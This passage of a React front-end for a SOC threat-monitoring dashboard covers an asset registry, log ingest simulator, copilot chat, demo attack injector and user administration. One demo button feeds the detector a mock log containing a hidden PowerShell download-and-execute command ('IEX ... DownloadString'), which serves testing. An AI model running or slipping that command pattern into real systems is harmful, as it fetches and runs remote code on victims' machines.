                              </div>
                            </div>
                          </div>
                        )}

                        {incidentTab === 'checklist' && (
                          <div className="space-y-2.5">
                            <span className="text-cyber-muted uppercase tracking-wider font-extrabold text-[9px] block mb-1">SOC Response Workflow Checklist</span>
                            <div className="space-y-2 bg-[#0b0f19]/40 border border-cyber-border p-3 rounded-lg">
                              {(checklists[selectedIncident.id] || []).map(item => (
                                <button 
                                  key={item.id} 
                                  onClick={() => toggleChecklist(selectedIncident.id, item.id)}
                                  className="w-full flex items-center space-x-3 text-left p-1.5 rounded hover:bg-cyber-panel/60 transition"
                                >
                                  {item.done ? (
                                    <CheckSquare className="h-4.5 w-4.5 text-cyber-success shrink-0" />
                                  ) : (
                                    <Square className="h-4.5 w-4.5 text-cyber-muted shrink-0" />
                                  )}
                                  <span className={`text-xxs leading-snug font-sans ${item.done ? 'line-through text-cyber-muted' : 'text-cyber-text'}`}>{item.text}</span>
                                </button>
                              ))}
                            </div>
                          </div>
                        )}

                        {incidentTab === 'raw' && (
                          <div className="bg-black/60 border border-cyber-border rounded-lg p-3 font-mono text-[10px] text-cyber-success whitespace-pre-wrap overflow-x-auto max-h-[300px] scrollbar-thin">
                            {JSON.stringify(selectedIncident, null, 2)}
                          </div>
                        )}
                      </div>

                      {/* Actions footer */}
                      <div className="border-t border-cyber-border pt-4 flex flex-col space-y-2">
                        <span className="text-xxs font-bold text-cyber-muted uppercase font-mono">Mitigation State Action</span>
                        <div className="flex gap-2">
                          <button 
                            onClick={() => handleUpdateIncidentStatus(selectedIncident.id, 'investigating')}
                            className="flex-1 bg-cyber-panel hover:bg-cyber-border border border-cyber-border text-cyber-warning text-xs font-semibold py-2 rounded transition"
                          >
                            Investigate
                          </button>
                          <button 
                            onClick={() => handleUpdateIncidentStatus(selectedIncident.id, 'resolved')}
                            className="flex-1 bg-cyber-panel hover:bg-cyber-border border border-cyber-border text-cyber-success text-xs font-semibold py-2 rounded transition"
                          >
                            Resolve
                          </button>
                          <button 
                            onClick={() => handleUpdateIncidentStatus(selectedIncident.id, 'false_positive')}
                            className="flex-1 bg-cyber-panel hover:bg-cyber-border border border-cyber-border text-cyber-muted text-xs font-semibold py-2 rounded transition"
                          >
                            False Pos
                          </button>
                        </div>
                      </div>
                    </div>
                  ) : (
                    <div className="flex-1 flex flex-col items-center justify-center text-cyber-muted font-mono text-xs">
                      <AlertTriangle className="h-8 w-8 text-cyber-border mb-2 animate-bounce" />
                      <span>Select an incident from the database to examine security variables.</span>
                    </div>
                  )}
                </div>

              </div>
            </div>
          )}

          {activeTab === 'assets' && (
            <div className="space-y-6 animate-fade-in">
              <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
                
                {/* Asset registry list */}
                <div className="lg:col-span-2 bg-cyber-panel border border-cyber-border rounded-xl p-5 shadow-2xl flex flex-col h-[600px]">
                  <h3 className="text-sm font-bold text-cyber-text mb-4 uppercase tracking-wider border-b border-cyber-border pb-2">Monitored Host Assets Registry</h3>
                  <div className="overflow-y-auto flex-1 scrollbar-thin">
                    <table className="w-full text-left text-xs border-collapse">
                      <thead>
                        <tr className="border-b border-cyber-border text-cyber-muted text-xxs font-mono">
                          <th className="py-2.5 font-semibold">Asset Name</th>
                          <th className="py-2.5 font-semibold">IP Address</th>
                          <th className="py-2.5 font-semibold">MAC Address</th>
                          <th className="py-2.5 font-semibold">Operating System</th>
                          <th className="py-2.5 font-semibold">Threat Criticality</th>
                        </tr>
                      </thead>
                      <tbody className="divide-y divide-cyber-border/45 font-mono">
                        {assets.map((ast) => (
                          <tr key={ast.id} className="hover:bg-cyber-panel/40 transition">
                            <td className="py-3 px-1 font-semibold font-sans text-cyber-text">{ast.name}</td>
                            <td className="py-3 text-cyber-primary">{ast.ip_address}</td>
                            <td className="py-3 text-cyber-muted">{ast.mac_address || 'N/A'}</td>
                            <td className="py-3 font-sans text-cyber-muted">{ast.os_type}</td>
                            <td className="py-3">
                              <span className={`px-2 py-0.5 rounded text-[10px] uppercase font-sans font-extrabold ${
                                ast.criticality === 'critical' ? 'bg-cyber-danger/10 text-cyber-danger border border-cyber-danger/30' :
                                ast.criticality === 'high' ? 'bg-cyber-warning/10 text-cyber-warning border border-cyber-warning/30' :
                                'bg-cyber-success/10 text-cyber-success border border-cyber-success/30'
                              }`}>{ast.criticality}</span>
                            </td>
                          </tr>
                        ))}
                        {assets.length === 0 && (
                          <tr>
                            <td colSpan={5} className="py-20 text-center text-cyber-muted font-sans">NO ASSETS LOADED. Seed the demo lab deck.</td>
                          </tr>
                        )}
                      </tbody>
                    </table>
                  </div>
                </div>

                {/* Add Asset Form */}
                <div className="bg-cyber-panel border border-cyber-border rounded-xl p-5 shadow-2xl h-[600px] flex flex-col">
                  <h3 className="text-sm font-bold text-cyber-text mb-4 uppercase tracking-wider flex items-center border-b border-cyber-border pb-2">
                    <Server className="h-5 w-5 mr-2 text-cyber-primary" /> Register New Asset
                  </h3>
                  <form onSubmit={handleCreateAsset} className="space-y-4 text-xs flex-1 flex flex-col justify-between">
                    <div className="space-y-3">
                      <div>
                        <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1">Asset Name</label>
                        <input 
                          type="text" 
                          required
                          value={newAsset.name}
                          onChange={(e) => setNewAsset({ ...newAsset, name: e.target.value })}
                          placeholder="e.g. Host Domain Controller"
                          className="w-full bg-cyber-bg border border-cyber-border rounded px-3 py-2 text-cyber-text focus:outline-none focus:border-cyber-primary"
                        />
                      </div>

                      <div>
                        <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1">IP Address</label>
                        <input 
                          type="text" 
                          required
                          value={newAsset.ip_address}
                          onChange={(e) => setNewAsset({ ...newAsset, ip_address: e.target.value })}
                          placeholder="e.g. 10.0.0.1"
                          className="w-full bg-cyber-bg border border-cyber-border rounded px-3 py-2 text-cyber-text focus:outline-none focus:border-cyber-primary font-mono"
                        />
                      </div>

                      <div>
                        <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1">MAC Address</label>
                        <input 
                          type="text" 
                          value={newAsset.mac_address}
                          onChange={(e) => setNewAsset({ ...newAsset, mac_address: e.target.value })}
                          placeholder="e.g. AA:BB:CC:DD:EE:FF"
                          className="w-full bg-cyber-bg border border-cyber-border rounded px-3 py-2 text-cyber-text focus:outline-none focus:border-cyber-primary font-mono"
                        />
                      </div>

                      <div>
                        <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1">Operating System</label>
                        <select 
                          value={newAsset.os_type}
                          onChange={(e) => setNewAsset({ ...newAsset, os_type: e.target.value })}
                          className="w-full bg-cyber-bg border border-cyber-border rounded px-3 py-2 text-cyber-text focus:outline-none focus:border-cyber-primary"
                        >
                          <option value="Linux">Linux</option>
                          <option value="Windows">Windows</option>
                          <option value="MacOS">MacOS</option>
                          <option value="Network">Network Device / Router</option>
                        </select>
                      </div>

                      <div>
                        <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1">Criticality</label>
                        <select 
                          value={newAsset.criticality}
                          onChange={(e) => setNewAsset({ ...newAsset, criticality: e.target.value })}
                          className="w-full bg-cyber-bg border border-cyber-border rounded px-3 py-2 text-cyber-text focus:outline-none focus:border-cyber-primary"
                        >
                          <option value="low">Low</option>
                          <option value="medium">Medium</option>
                          <option value="high">High</option>
                          <option value="critical">Critical</option>
                        </select>
                      </div>
                    </div>

                    <button 
                      type="submit"
                      className="w-full bg-cyber-primary hover:bg-cyan-500 text-black font-bold py-2.5 rounded transition tracking-wider uppercase mt-4"
                    >
                      Register Asset
                    </button>
                  </form>
                </div>

              </div>
            </div>
          )}

          {activeTab === 'logs' && (
            <div className="space-y-6 animate-fade-in">
              <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
                
                {/* Live Logs Stream Terminal */}
                <div className="lg:col-span-2 bg-cyber-panel border border-cyber-border rounded-xl p-5 flex flex-col h-[650px] shadow-2xl">
                  <div className="flex justify-between items-center border-b border-cyber-border pb-3 mb-4">
                    <h3 className="text-sm font-bold text-cyber-text uppercase tracking-wider flex items-center">
                      <Terminal className="h-5 w-5 mr-2 text-cyber-success" /> Live Telemetry Log stream
                    </h3>
                    <div className="flex items-center space-x-2 text-xxs font-mono">
                      <Filter className="h-3 w-3 text-cyber-muted" />
                      <select 
                        value={logFilter}
                        onChange={(e) => setLogFilter(e.target.value as any)}
                        className="bg-[#0b0f19] border border-cyber-border rounded px-2 py-1 text-cyber-text"
                      >
                        <option value="all">ALL LOGS</option>
                        <option value="auth">AUTH</option>
                        <option value="network">NETWORK</option>
                        <option value="process">PROCESS</option>
                        <option value="firewall">FIREWALL</option>
                      </select>
                    </div>
                  </div>

                  <div className="flex-1 bg-black/50 border border-cyber-border/80 rounded-lg p-4 font-mono text-[10px] text-cyber-success overflow-y-auto space-y-1.5 scrollbar-thin">
                    {logs
                      .filter(l => logFilter === 'all' ? true : l.log_type === logFilter)
                      .map((log) => (
                        <div key={log.id} className="hover:bg-white/5 p-1 rounded transition border-l-2 border-cyber-border/50">
                          <span className="text-cyber-muted">[{new Date(log.timestamp).toLocaleTimeString()}]</span>{' '}
                          <span className={`uppercase font-bold ${
                            log.severity === 'critical' ? 'text-cyber-danger' :
                            log.severity === 'warning' ? 'text-cyber-warning' : 'text-cyber-success'
                          }`}>
                            [{log.severity}]
                          </span>{' '}
                          <span className="text-cyber-primary">({log.log_type})</span>{' '}
                          <span className="text-cyber-text">{JSON.stringify(log.raw_payload)}</span>
                        </div>
                      ))}
                    {logs.length === 0 && (
                      <div className="text-center text-cyber-muted py-32 animate-pulse text-xs">
                        Listening for network security syslog telemetry...
                      </div>
                    )}
                  </div>
                </div>

                {/* Log Ingest Simulator */}
                <div className="bg-cyber-panel border border-cyber-border rounded-xl p-5 shadow-2xl h-[650px] flex flex-col justify-between">
                  <div>
                    <h3 className="text-sm font-bold text-cyber-text mb-4 uppercase tracking-wider flex items-center border-b border-cyber-border pb-2">
                      <Activity className="h-5 w-5 mr-2 text-cyber-warning animate-pulse" /> Manual Log Ingestor
                    </h3>
                    <form onSubmit={handleIngest} className="space-y-3.5 text-xs">
                      <div>
                        <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1">Target Asset IP</label>
                        <select 
                          value={simulateLog.asset_ip}
                          onChange={(e) => setSimulateLog({ ...simulateLog, asset_ip: e.target.value })}
                          className="w-full bg-cyber-bg border border-cyber-border rounded px-3 py-2 text-cyber-text font-mono focus:outline-none focus:border-cyber-primary"
                        >
                          <option value="">None / External Host</option>
                          {assets.map(ast => (
                            <option key={ast.id} value={ast.ip_address}>{ast.name} ({ast.ip_address})</option>
                          ))}
                        </select>
                      </div>

                      <div>
                        <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1">Log Type</label>
                        <select 
                          value={simulateLog.log_type}
                          onChange={(e) => setSimulateLog({ ...simulateLog, log_type: e.target.value })}
                          className="w-full bg-cyber-bg border border-cyber-border rounded px-3 py-2 text-cyber-text focus:outline-none focus:border-cyber-primary"
                        >
                          <option value="auth">Authentication Event (SSH)</option>
                          <option value="network">Network Traffic (TCP/UDP)</option>
                          <option value="process">Process Execution Activity</option>
                          <option value="firewall">Firewall Ingress/Egress</option>
                        </select>
                      </div>

                      <div>
                        <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1">Severity</label>
                        <select 
                          value={simulateLog.severity}
                          onChange={(e) => setSimulateLog({ ...simulateLog, severity: e.target.value })}
                          className="w-full bg-cyber-bg border border-cyber-border rounded px-3 py-2 text-cyber-text focus:outline-none focus:border-cyber-primary"
                        >
                          <option value="info">Info</option>
                          <option value="warning">Warning</option>
                          <option value="error">Error</option>
                          <option value="critical">Critical</option>
                        </select>
                      </div>

                      {/* Dynamic Fields based on Type */}
                      {simulateLog.log_type === 'auth' && (
                        <div className="space-y-2 bg-black/20 p-2.5 rounded border border-cyber-border/60">
                          <div>
                            <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1">Target Account</label>
                            <input 
                              type="text"
                              value={simulateLog.username}
                              onChange={(e) => setSimulateLog({ ...simulateLog, username: e.target.value })}
                              className="w-full bg-cyber-bg border border-cyber-border rounded px-2.5 py-1 text-cyber-text"
                            />
                          </div>
                          <div>
                            <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1">Auth Action</label>
                            <select 
                              value={simulateLog.action}
                              onChange={(e) => setSimulateLog({ ...simulateLog, action: e.target.value })}
                              className="w-full bg-cyber-bg border border-cyber-border rounded px-2.5 py-1 text-cyber-text"
                            >
                              <option value="failed_login">Failed Login Attempt</option>
                              <option value="login_success">Successful Login</option>
                            </select>
                          </div>
                        </div>
                      )}

                      {(simulateLog.log_type === 'network' || simulateLog.log_type === 'firewall') && (
                        <div className="space-y-2 bg-black/20 p-2.5 rounded border border-cyber-border/60 font-mono">
                          <div>
                            <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1">Bytes Transferred</label>
                            <input 
                              type="number"
                              value={simulateLog.bytes}
                              onChange={(e) => setSimulateLog({ ...simulateLog, bytes: e.target.value })}
                              className="w-full bg-cyber-bg border border-cyber-border rounded px-2.5 py-1 text-cyber-text"
                            />
                          </div>
                          <div>
                            <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1">Dest Port</label>
                            <input 
                              type="number"
                              value={simulateLog.port}
                              onChange={(e) => setSimulateLog({ ...simulateLog, port: e.target.value })}
                              className="w-full bg-cyber-bg border border-cyber-border rounded px-2.5 py-1 text-cyber-text"
                            />
                          </div>
                        </div>
                      )}

                      {simulateLog.log_type === 'process' && (
                        <div className="space-y-2 bg-black/20 p-2.5 rounded border border-cyber-border/60">
                          <div>
                            <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1">Executing Command</label>
                            <input 
                              type="text"
                              value={simulateLog.command}
                              onChange={(e) => setSimulateLog({ ...simulateLog, command: e.target.value })}
                              className="w-full bg-cyber-bg border border-cyber-border rounded px-2.5 py-1 text-cyber-text font-mono"
                            />
                          </div>
                        </div>
                      )}
                    </form>
                  </div>

                  <button 
                    onClick={(e) => handleIngest(e)}
                    className="w-full bg-cyber-warning hover:bg-yellow-500 text-black font-bold py-2.5 rounded transition tracking-wider uppercase mt-4"
                  >
                    Dispatch Log Event
                  </button>
                </div>

              </div>
            </div>
          )}

          {activeTab === 'copilot' && (
            <div className="bg-cyber-panel border border-cyber-border rounded-xl p-5 flex flex-col h-[650px] shadow-lg animate-fade-in justify-between">
              <div className="flex items-center justify-between border-b border-cyber-border pb-3 mb-4">
                <h3 className="text-sm font-bold text-cyber-text uppercase tracking-wider flex items-center">
                  <Shield className="h-5 w-5 mr-2 text-cyber-primary animate-pulse" /> Cognitive Incident Response Copilot
                </h3>
                <span className="text-xxs font-mono bg-cyber-primary/10 border border-cyber-primary/30 text-cyber-primary px-2.5 py-1 rounded-full font-bold">
                  LOCAL OLLAMA: qwen2.5:1.5b
                </span>
              </div>

              {/* Chat Thread */}
              <div className="flex-1 overflow-y-auto space-y-4 p-4 bg-[#0a0f19]/60 border border-cyber-border/70 rounded-lg mb-4 flex flex-col scrollbar-thin">
                {chatMessages.map((msg, index) => (
                  <div 
                    key={index}
                    className={`max-w-[75%] rounded-xl p-3 text-xs leading-relaxed font-sans border ${
                      msg.role === 'user' 
                        ? 'bg-cyber-primary/10 border-cyber-primary/20 text-cyber-text self-end' 
                        : 'bg-cyber-panel/80 border-cyber-border text-cyber-muted self-start'
                    }`}
                  >
                    <span className="block text-[9px] font-bold text-cyber-primary uppercase mb-1 font-mono tracking-wider">
                      {msg.role === 'user' ? 'SOC Analyst' : 'AI Security Copilot'}
                    </span>
                    <span className="whitespace-pre-line">{msg.content}</span>
                  </div>
                ))}
                {chatLoading && (
                  <div className="bg-cyber-panel border border-cyber-border max-w-[70%] rounded-xl p-3 text-xs text-cyber-muted self-start animate-pulse font-mono">
                    Copilot is consulting security policy neural weights...
                  </div>
                )}
              </div>

              {/* Quick Prompt Selection Panel */}
              <div className="grid grid-cols-1 md:grid-cols-3 gap-2 mb-3.5 text-xxs font-semibold">
                <button 
                  onClick={() => triggerQuickChat("Can you write a mitigation playbook template for SSH dictionary brute force attacks?")}
                  className="bg-[#0c1424] hover:bg-[#131d33] border border-cyber-border p-2 rounded-lg text-cyber-muted text-left transition"
                >
                  &gt; Generate SSH playbook
                </button>
                <button 
                  onClick={() => triggerQuickChat("Explain the risk score formula using severity, confidence, and asset criticality.")}
                  className="bg-[#0c1424] hover:bg-[#131d33] border border-cyber-border p-2 rounded-lg text-cyber-muted text-left transition"
                >
                  &gt; Explain risk scoring
                </button>
                <button 
                  onClick={() => triggerQuickChat("Suggest an incident response checklist for a Domain Controller command anomaly.")}
                  className="bg-[#0c1424] hover:bg-[#131d33] border border-cyber-border p-2 rounded-lg text-cyber-muted text-left transition"
                >
                  &gt; Generate investigation checklist
                </button>
              </div>

              {/* Message Input Form */}
              <form onSubmit={handleChat} className="flex gap-2">
                <input 
                  type="text" 
                  disabled={chatLoading}
                  value={chatInput}
                  onChange={(e) => setChatInput(e.target.value)}
                  placeholder="Ask the AI copilot to write post-mortems or analyze threat vectors..."
                  className="flex-1 bg-cyber-bg border border-cyber-border rounded-lg px-4 py-2 text-xs text-cyber-text focus:outline-none focus:border-cyber-primary"
                />
                <button 
                  type="submit"
                  disabled={chatLoading || !chatInput.trim()}
                  className="bg-cyber-primary hover:bg-cyan-500 disabled:opacity-50 text-black px-4 rounded-lg transition flex items-center justify-center font-bold"
                >
                  <Send className="h-4 w-4" />
                </button>
              </form>
            </div>
          )}

          {activeTab === 'demo' && (
            <div className="space-y-6 animate-fade-in">
              <div className="bg-cyber-panel border border-cyber-border rounded-xl p-6">
                <h2 className="text-xl font-extrabold text-white tracking-wide uppercase">SOC Cyber Simulation Lab</h2>
                <p className="text-xs text-cyber-muted mt-1">One-click seed tool to populate database and test ML scoring algorithms on live intrusion models.</p>
              </div>

              <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
                
                {/* One Click Database Seeder Card */}
                <div className="bg-cyber-panel/40 backdrop-blur border border-cyber-border rounded-xl p-5 flex flex-col justify-between h-[300px]">
                  <div>
                    <h3 className="text-sm font-bold text-cyber-text mb-2 uppercase tracking-wider flex items-center">
                      <Database className="h-5 w-5 mr-2 text-cyber-primary" /> One-Click Seed Database
                    </h3>
                    <p className="text-xs text-cyber-muted leading-relaxed font-sans mt-2">
                      Registers standard mission-critical assets (Domain Controller, Database servers) and streams mock intrusion logs to the ingestion REST API. This triggers the threat classifier and logs anomalies in real-time.
                    </p>
                  </div>
                  <button 
                    onClick={handleSeedDemoData}
                    className="w-full bg-cyber-primary hover:bg-cyan-500 text-black font-bold py-3 rounded-lg transition uppercase tracking-wider text-xs"
                  >
                    Seed Database Environment
                  </button>
                </div>

                {/* Attack Scenario Runner */}
                <div className="bg-cyber-panel/40 backdrop-blur border border-cyber-border rounded-xl p-5 flex flex-col justify-between h-[300px]">
                  <div>
                    <h3 className="text-sm font-bold text-cyber-text mb-2 uppercase tracking-wider flex items-center">
                      <Skull className="h-5 w-5 mr-2 text-cyber-danger" /> Attack Scenario Injector
                    </h3>
                    <p className="text-xs text-cyber-muted leading-relaxed font-sans mt-2">
                      Simulate a single threat scenario directly onto your assets. Choose a playbook to inject:
                    </p>
                    <div className="grid grid-cols-2 gap-2 mt-4 text-xxs font-bold">
                      <button 
                        onClick={() => handleIngest(undefined, { log_type: 'auth', severity: 'critical', username: 'root', action: 'failed_login', port: '22', asset_ip: '10.0.0.4' })}
                        className="bg-black/20 border border-cyber-border p-2 rounded hover:bg-cyber-panel transition text-left"
                      >
                        ⚡ SSH Dictionary attack
                      </button>
                      <button 
                        onClick={() => handleIngest(undefined, { log_type: 'process', severity: 'critical', command: 'powershell.exe -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString' })}
                        className="bg-black/20 border border-cyber-border p-2 rounded hover:bg-cyber-panel transition text-left"
                      >
                        ⚡ Powershell Backdoor
                      </button>
                      <button 
                        onClick={() => handleIngest(undefined, { log_type: 'network', severity: 'critical', bytes: '990000000', port: '443', asset_ip: '10.0.0.120' })}
                        className="bg-black/20 border border-cyber-border p-2 rounded hover:bg-cyber-panel transition text-left"
                      >
                        ⚡ Database exfiltration
                      </button>
                      <button 
                        onClick={() => handleIngest(undefined, { log_type: 'firewall', severity: 'warning', bytes: '64', port: '80', asset_ip: '10.0.0.80' })}
                        className="bg-black/20 border border-cyber-border p-2 rounded hover:bg-cyber-panel transition text-left"
                      >
                        ⚡ Network Port scan
                      </button>
                    </div>
                  </div>
                  <div className="text-[10px] text-cyber-muted font-mono uppercase text-center mt-2">
                    Logs will stream into active WebSocket channels instantly.
                  </div>
                </div>

              </div>
            </div>
          )}

          {activeTab === 'users' && user?.role === 'admin' && (
            <div className="space-y-6 animate-fade-in">
              <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
                
                {/* Users Role Management */}
                <div className="bg-cyber-panel border border-cyber-border rounded-xl p-5 shadow-2xl flex flex-col h-[550px]">
                  <h3 className="text-sm font-bold text-cyber-text mb-4 uppercase tracking-wider border-b border-cyber-border pb-2">User Identity & Privilege Access</h3>
                  <div className="overflow-y-auto flex-1 scrollbar-thin">
                    <table className="w-full text-left text-xs border-collapse">
                      <thead>
                        <tr className="border-b border-cyber-border text-cyber-muted text-xxs font-mono">
                          <th className="py-2 font-semibold">User</th>
                          <th className="py-2 font-semibold">Email</th>
                          <th className="py-2 font-semibold">Current Role</th>
                          <th className="py-2 font-semibold text-right">Update Privileges</th>
                        </tr>
                      </thead>
                      <tbody className="divide-y divide-cyber-border/45 font-mono">
                        {usersList.map(usr => (
                          <tr key={usr.id} className="hover:bg-cyber-panel/40">
                            <td className="py-3 font-semibold font-sans text-cyber-text">{usr.username}</td>
                            <td className="py-3 text-cyber-muted">{usr.email}</td>
                            <td className="py-3 text-cyber-primary uppercase">{usr.role}</td>
                            <td className="py-3 text-right">
                              <select 
                                value={usr.role}
                                onChange={(e) => handleUserRoleUpdate(usr.id, e.target.value)}
                                className="bg-[#0b0f19] border border-cyber-border rounded text-cyber-text text-xxs p-1"
                              >
                                <option value="viewer">Viewer</option>
                                <option value="analyst">Analyst</option>
                                <option value="admin">Admin</option>
                              </select>
                            </td>
                          </tr>
                        ))}
                      </tbody>
                    </table>
                  </div>
                </div>

                {/* System Audit logs */}
                <div className="bg-cyber-panel border border-cyber-border rounded-xl p-5 flex flex-col h-[550px] shadow-2xl">
                  <h3 className="text-sm font-bold text-cyber-text mb-4 uppercase tracking-wider flex items-center border-b border-cyber-border pb-2">
                    <FileText className="h-5 w-5 mr-2 text-cyber-primary" /> Admin Audit Logs Trail
                  </h3>
                  <div className="flex-1 overflow-y-auto space-y-2.5 font-mono text-[10px] text-cyber-muted bg-black/30 p-4 border border-cyber-border/60 rounded-lg scrollbar-thin">
                    {auditLogs.map((log) => (
                      <div key={log.id} className="border-b border-cyber-border/30 pb-2">
                        <div className="flex justify-between font-bold text-cyber-text mb-0.5">
                          <span>ACTION: {log.action.toUpperCase()}</span>
                          <span>{new Date(log.timestamp).toLocaleString()}</span>
                        </div>
                        <div>IP: {log.ip_address || 'system'}</div>
                        <div className="text-cyber-primary font-semibold">{log.details}</div>
                      </div>
                    ))}
                    {auditLogs.length === 0 && (
                      <div className="text-center py-20">NO AUDIT LOGS IN DATABASE</div>
                    )}
                  </div>
                </div>

              </div>
            </div>
          )}
        </main>
      </div>
    </div>
  );
}

function App() {
  const [isRegister, setIsRegister] = useState(false);
  const [authForm, setAuthForm] = useState({ username: '', email: '', password: '' });
  const [authError, setAuthError] = useState('');
  const [loadingForm, setLoadingForm] = useState(false);

  return (
    <AuthProvider>
      <AuthWrapper 
        isRegister={isRegister}
        setIsRegister={setIsRegister}
        authForm={authForm}
        setAuthForm={setAuthForm}
        authError={authError}
        setAuthError={setAuthError}
        loadingForm={loadingForm}
        setLoadingForm={setLoadingForm}
      />
    </AuthProvider>
  );
}

function AuthWrapper({ 
  isRegister, setIsRegister, authForm, setAuthForm, 
  authError, setAuthError, loadingForm, setLoadingForm 
}: any) {
  const { user, login, loading } = useAuth();

  const handleAuthSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setAuthError('');
    setLoadingForm(true);

    try {
      if (isRegister) {
        // Register
        const res = await fetch('/api/auth/register', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            username: authForm.username,
            email: authForm.email,
            password: authForm.password
          })
        });
        if (res.ok) {
          // Auto login after registration
          const loginRes = await fetch('/api/auth/login', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              username_or_email: authForm.username,
              password: authForm.password
            })
          });
          if (loginRes.ok) {
            const data = await loginRes.json();
            await login(data.access_token);
          } else {
            setIsRegister(false);
            setAuthError('Registration completed. Please log in.');
          }
        } else {
          const err = await res.json();
          setAuthError(err.detail || "Registration failed. Username/Email may be taken.");
        }
      } else {
        // Login
        const res = await fetch('/api/auth/login', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            username_or_email: authForm.username,
            password: authForm.password
          })
        });
        if (res.ok) {
          const data = await res.json();
          await login(data.access_token);
        } else {
          setAuthError('Incorrect username/email or password');
        }
      }
    } catch (e) {
      setAuthError('Failed to communicate with authentication gateway.');
    } finally {
      setLoadingForm(false);
    }
  };

  if (loading) {
    return (
      <div className="min-h-screen bg-cyber-bg text-cyber-text flex flex-col items-center justify-center font-mono">
        <div className="relative mb-4">
          <div className="absolute -inset-2 rounded-full bg-cyber-primary/30 blur-md animate-ping" />
          <Shield className="relative h-12 w-12 text-cyber-primary animate-pulse" />
        </div>
        <span className="text-xs tracking-widest text-cyber-muted animate-bounce uppercase">Accessing Security Gateway Tunnel...</span>
      </div>
    );
  }

  if (user) {
    return <Dashboard />;
  }

  return (
    <div className="min-h-screen bg-cyber-bg flex items-center justify-center p-4 selection:bg-cyber-primary/30">
      <div className="max-w-md w-full bg-cyber-panel/60 backdrop-blur-md border border-white/10 rounded-2xl p-8 shadow-2xl relative overflow-hidden transition-all duration-300 hover:border-cyber-primary/30">
        
        {/* Ambient Glows */}
        <div className="absolute -top-24 -left-24 w-48 h-48 rounded-full bg-cyber-primary/15 blur-3xl pointer-events-none" />
        <div className="absolute -bottom-24 -right-24 w-48 h-48 rounded-full bg-cyber-danger/10 blur-3xl pointer-events-none" />

        <div className="flex flex-col items-center mb-6">
          <div className="relative mb-3">
            <div className="absolute -inset-1 rounded-full bg-cyber-primary/35 blur-md" />
            <Shield className="relative h-12 w-12 text-cyber-primary" />
          </div>
          <h2 className="text-xl font-extrabold tracking-wider text-cyber-text">
            SENTINEL<span className="text-cyber-primary font-light">AI</span>
          </h2>
          <p className="text-xxs text-cyber-muted tracking-widest uppercase font-mono mt-1">SOC GATEWAY INTERFACE</p>
        </div>

        {authError && (
          <div className="bg-cyber-danger/10 border border-cyber-danger/30 text-cyber-danger text-xxs p-3 rounded-lg mb-4 font-mono text-center">
            {authError}
          </div>
        )}

        <form onSubmit={handleAuthSubmit} className="space-y-4 text-xs">
          {isRegister ? (
            <>
              <div>
                <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1 font-mono">Username</label>
                <input 
                  type="text" 
                  required
                  value={authForm.username}
                  onChange={(e) => setAuthForm({ ...authForm, username: e.target.value })}
                  placeholder="Enter alias"
                  className="w-full bg-[#0b0f19]/90 border border-cyber-border rounded-lg px-3 py-2 text-cyber-text focus:outline-none focus:border-cyber-primary"
                />
              </div>

              <div>
                <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1 font-mono">Email Address</label>
                <input 
                  type="email" 
                  required
                  value={authForm.email}
                  onChange={(e) => setAuthForm({ ...authForm, email: e.target.value })}
                  placeholder="Enter corporate email"
                  className="w-full bg-[#0b0f19]/90 border border-cyber-border rounded-lg px-3 py-2 text-cyber-text focus:outline-none focus:border-cyber-primary"
                />
              </div>
            </>
          ) : (
            <div>
              <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1 font-mono">Username / Email</label>
              <input 
                type="text" 
                required
                value={authForm.username}
                onChange={(e) => setAuthForm({ ...authForm, username: e.target.value })}
                placeholder="Enter alias or email"
                className="w-full bg-[#0b0f19]/90 border border-cyber-border rounded-lg px-3 py-2 text-cyber-text focus:outline-none focus:border-cyber-primary"
              />
            </div>
          )}

          <div>
            <label className="block text-cyber-muted uppercase tracking-wider font-bold mb-1 font-mono">Authentication Key</label>
            <input 
              type="password" 
              required
              value={authForm.password}
              onChange={(e) => setAuthForm({ ...authForm, password: e.target.value })}
              placeholder="Enter passphrase"
              className="w-full bg-[#0b0f19]/90 border border-cyber-border rounded-lg px-3 py-2 text-cyber-text focus:outline-none focus:border-cyber-primary font-mono"
            />
          </div>

          <button 
            type="submit"
            disabled={loadingForm}
            className="w-full bg-cyber-primary hover:bg-cyan-500 disabled:opacity-50 text-black font-extrabold py-3 rounded-lg transition tracking-widest uppercase font-mono mt-3"
          >
            {loadingForm ? 'SYNCHRONIZING SYSCALLS...' : isRegister ? 'CREATE IDENTITY' : 'ESTABLISH LINK'}
          </button>
        </form>

        <div className="mt-6 text-center text-xs">
          <button 
            onClick={() => { setIsRegister(!isRegister); setAuthError(''); }}
            className="text-cyber-muted hover:text-cyber-primary transition font-semibold"
          >
            {isRegister ? 'Return to Identity Sign-In' : "Request New Privilege Token"}
          </button>
        </div>
      </div>
    </div>
  );
}

export default App;
